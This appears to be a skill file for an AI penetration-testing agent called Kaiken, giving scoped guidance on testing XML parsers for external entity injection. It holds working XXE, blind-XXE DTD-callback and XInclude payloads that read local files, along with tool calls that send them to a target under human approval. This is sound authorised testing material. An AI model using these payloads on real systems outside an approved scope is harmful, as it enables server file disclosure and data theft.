---
name: xxe
description: "Load when an endpoint or uploaded document is parsed as XML and may resolve external entities."
---

# XML external entity injection

## When to use
- XML request bodies, SOAP services and SAML endpoints.
- File uploads parsed as XML: SVG, DOCX, XLSX, PPTX, RSS, config imports.
- Any parser that accepts DTDs or external entities.
- Only test targets listed in recorded scope.

## Understand the surface
- Locate XML parsers and their library defaults: Java, .NET, PHP, Python, Node.
- Check whether the endpoint accepts XML content types and whether it also accepts JSON.
- For file formats, identify which parts are XML and parsed server-side.
- Read error output for parser names and version hints.

## High-value probes
- Baseline a valid XML document and note the normal response.
- Send a simple entity inside an element and inside an attribute.
- External entity with a harmless local file, then use `&xxe;` in the body:
```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<root>&xxe;</root>
```
- On Windows try `file:///c:/windows/win.ini` only as a harmless proof file. Do not read credential files or source code.
- Parameter entity pointing to an external DTD on a host you control to confirm blind XXE:
```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://127.0.0.1:PORT/kaiken.dtd">
  %dtd;
]>
<root/>
```
- Listener limits: the Kaiken callback listener is HTTP only and binds to loopback by default. It has no DNS callbacks. A remote target cannot reach `127.0.0.1` on your machine unless the operator starts the MCP server with `--oob-network` and a reachable `public_url`; otherwise host the DTD on an in-scope controlled HTTP endpoint. Do not point the DTD or entity at third-party systems.
- Tiny expansion probe to check DTD processing, with low entity counts. Stop at the first sign of expansion. Billion-laughs style probes are resource exhaustion and need separate approval; do not run large expansion payloads.
- XInclude probe: `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/hostname"/>`.
- For SVG, put the DTD at the top of the uploaded file, then fetch the processed image or report.
- Do not read credential files or source code. A harmless hostname proof is enough.

## Prove it
- Show the parser resolving the entity: the response contains the harmless file content, or your listener or in-scope DTD host receives a request from the target.
- For blind XXE, show the callback log with the target's address and timestamp and a control request without the DTD that receives nothing.
- Parser errors that mention DTDs are a lead. They confirm the DTD was seen. Prefer a resolution proof.
- If only internal entity expansion works, label it as entity expansion with lower impact.

## Retest property
- DTD processing and external entity resolution are disabled. The old file-content proof and the OOB callback no longer occur while valid XML still parses.

## Reporting notes
- Capture the XML body, response snippet and callback log. Redact hostnames and paths if sensitive.
- Avoid claiming file read or RCE from one error message or from internal entity expansion alone.

## With Kaiken
- Tools: `http_request` (MCP: `kaiken_http_request`) for approved XML POSTs and uploaded document requests, `http_diff` (MCP: `kaiken_http_diff`), `oob_start`, `oob_new_url` and `oob_poll` (MCP: `kaiken_oob`) for the DTD callback, `python_exec` (MCP: `kaiken_sandbox`) for building a small SVG or DOCX with standard-library tools, `load_skill`.
- Ready call: `http_request(method="GET", url="{target_url}/parse")` baseline; after approval `http_request(method="POST", url="{target_url}/parse", headers={"Content-Type": "application/xml"}, body="<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"file:///etc/hostname\">]><root>&xxe;</root>", hypothesis_id="H-1")`; for blind XXE start `oob_start(reply_content_type="application/xml-dtd", reply_body="<!ENTITY % kaiken SYSTEM \"file:///etc/hostname\">")` and use `oob_new_url(label="xxe")` in the DTD SYSTEM URL.
- Approval: read-only GET requests need no approval. Any write request, method override or request with a body (including XML POSTs and uploads) needs the `http-write` approval; active tests need a hypothesis approval; never self-approve. The user records approvals with `kaiken approve H-1 --reason "why" --by NAME` (or `--allow-active` / `--allow-write` on `kaiken scan`).

## Sources
- OWASP XML External Entity Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- OWASP WSTG, Testing for XML Injection: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/07-Testing_for_XML_Injection
- CWE-611, Improper Restriction of XML External Entity Reference: https://cwe.mitre.org/data/definitions/611.html
